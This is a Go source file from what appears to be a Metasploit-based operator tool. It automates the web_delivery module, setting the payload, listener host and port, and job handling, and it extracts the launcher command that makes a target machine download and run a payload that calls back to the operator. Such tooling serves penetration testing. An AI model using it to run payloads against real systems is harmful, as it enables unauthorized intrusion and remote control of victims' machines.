package engine

import (
	"context"
	"encoding/json"
	"fmt"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/jolovicdev/hayduk/internal/msfrpc"
	"github.com/jolovicdev/hayduk/internal/protocol"
)

// Target indices for exploit/multi/script/web_delivery.
var webDeliveryTargets = map[string]int{
	"python": 0, "php": 1, "psh": 2, "regsvr32": 3, "linux": 7, "osx": 8,
}

var (
	webDeliveryJobRe     = regexp.MustCompile(`background job (\d+)`)
	webDeliveryURLRe     = regexp.MustCompile(`Using URL: (\S+)`)
	webDeliveryPayloadRe = regexp.MustCompile(`^[a-z0-9_]+(?:/[a-z0-9_]+)+$`)
	webDeliveryIfaceRe   = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9_.:-]*$`)
)

func validWebDeliveryHost(host string) bool {
	return validHostToken(host) || (len(host) <= 253 && !strings.HasPrefix(host, "-") && webDeliveryIfaceRe.MatchString(host))
}

func isStatusLine(trimmed string) bool {
	return len(trimmed) >= 3 && trimmed[0] == '[' && trimmed[2] == ']' && strings.IndexByte("*+-!", trimmed[1]) >= 0
}

func (e *Engine) webDelivery(ctx context.Context, rpc msfrpc.RPCCaller, operator, ws string, p protocol.WebDeliveryParams) (json.RawMessage, *protocol.ErrorBody) {
	targetName := strings.ToLower(strings.TrimSpace(p.Target))
	target, ok := webDeliveryTargets[targetName]
	if !ok {
		return nil, badParam("target must be python, php, psh, regsvr32, linux, or osx")
	}
	payloadName := strings.TrimSpace(p.Payload)
	if !webDeliveryPayloadRe.MatchString(payloadName) {
		return nil, badParam("invalid payload name")
	}
	lhost := strings.TrimSpace(p.Lhost)
	if !validWebDeliveryHost(lhost) {
		return nil, badParam("invalid lhost")
	}
	if !validPort(p.Lport) {
		return nil, badParam("lport must be between 1 and 65535")
	}
	srvPort := p.SrvPort
	if srvPort == 0 {
		srvPort = 8080
	}
	if !validPort(srvPort) {
		return nil, badParam("srvPort must be between 1 and 65535")
	}
	srvHost := strings.TrimSpace(p.SrvHost)
	if srvHost == "" {
		srvHost = lhost
	}
	if !validWebDeliveryHost(srvHost) {
		return nil, badParam("invalid srvHost")
	}
	lines := []string{
		"use exploit/multi/script/web_delivery",
		"set PAYLOAD " + consoleArg(payloadName),
		"set LHOST " + consoleArg(lhost),
		fmt.Sprintf("set LPORT %d", p.Lport),
		"set SRVHOST " + consoleArg(srvHost),
		fmt.Sprintf("set SRVPORT %d", srvPort),
		"set URIPATH " + randomName(),
		fmt.Sprintf("set TARGET %d", target),
		"exploit -j",
	}
	out, err := e.lockedUtilityConsoleUntil(ctx, rpc, lines, webDeliverySettled)
	jobID := -1
	if m := webDeliveryJobRe.FindStringSubmatch(out); m != nil {
		if id, convErr := strconv.Atoi(m[1]); convErr == nil {
			jobID = id
		}
	}
	stopStartedJob := func() {
		if jobID >= 0 {
			sctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
			defer cancel()
			_ = msfrpc.StopJob(sctx, rpc, strconv.Itoa(jobID))
		}
	}
	if err != nil {
		stopStartedJob()
		return nil, mapErr(err)
	}
	if hasErrorLine(out) {
		stopStartedJob()
		return nil, &protocol.ErrorBody{Code: protocol.CodeInternal, Message: "web delivery failed: " + errorLine(out)}
	}
	command := webDeliveryCommand(out)
	if command == "" {
		stopStartedJob()
		return nil, &protocol.ErrorBody{Code: protocol.CodeInternal, Message: "web delivery produced no launcher command: " + errorLine(out)}
	}
	url := ""
	if m := webDeliveryURLRe.FindStringSubmatch(out); m != nil {
		url = m[1]
	}
	if jobID >= 0 {
		e.registerListener(operator, jobID, payloadName, map[string]interface{}{"LHOST": lhost, "LPORT": p.Lport})
		e.eventfOpIn(ws, operator, protocol.LevelSuccess, "web delivery (%s) serving %s as job %d", targetName, url, jobID)
	} else {
		e.eventfOpIn(ws, operator, protocol.LevelWarn, "web delivery (%s) serving %s (job id unknown)", targetName, url)
	}
	return mustJSON(protocol.WebDeliveryPayload{JobID: jobID, URL: url, Command: command, Target: targetName}), nil
}

// webDeliveryCommandLine finds the first non-empty, non-status line after the launcher banner.
func webDeliveryCommandLine(out string) (cmd string, terminated bool) {
	idx := strings.Index(out, "Run the following command on the target machine")
	if idx < 0 {
		return "", false
	}
	nl := strings.IndexByte(out[idx:], '\n')
	if nl < 0 {
		return "", false
	}
	for _, line := range strings.SplitAfter(out[idx+nl+1:], "\n") {
		if trimmed := strings.TrimSpace(line); trimmed != "" && !isStatusLine(trimmed) {
			return trimmed, strings.HasSuffix(line, "\n")
		}
	}
	return "", false
}

func webDeliverySettled(out string) bool {
	if hasErrorLine(out) {
		return true
	}
	if !webDeliveryJobRe.MatchString(out) {
		return false
	}
	_, terminated := webDeliveryCommandLine(out)
	return terminated
}

func webDeliveryCommand(out string) string {
	cmd, _ := webDeliveryCommandLine(out)
	return cmd
}
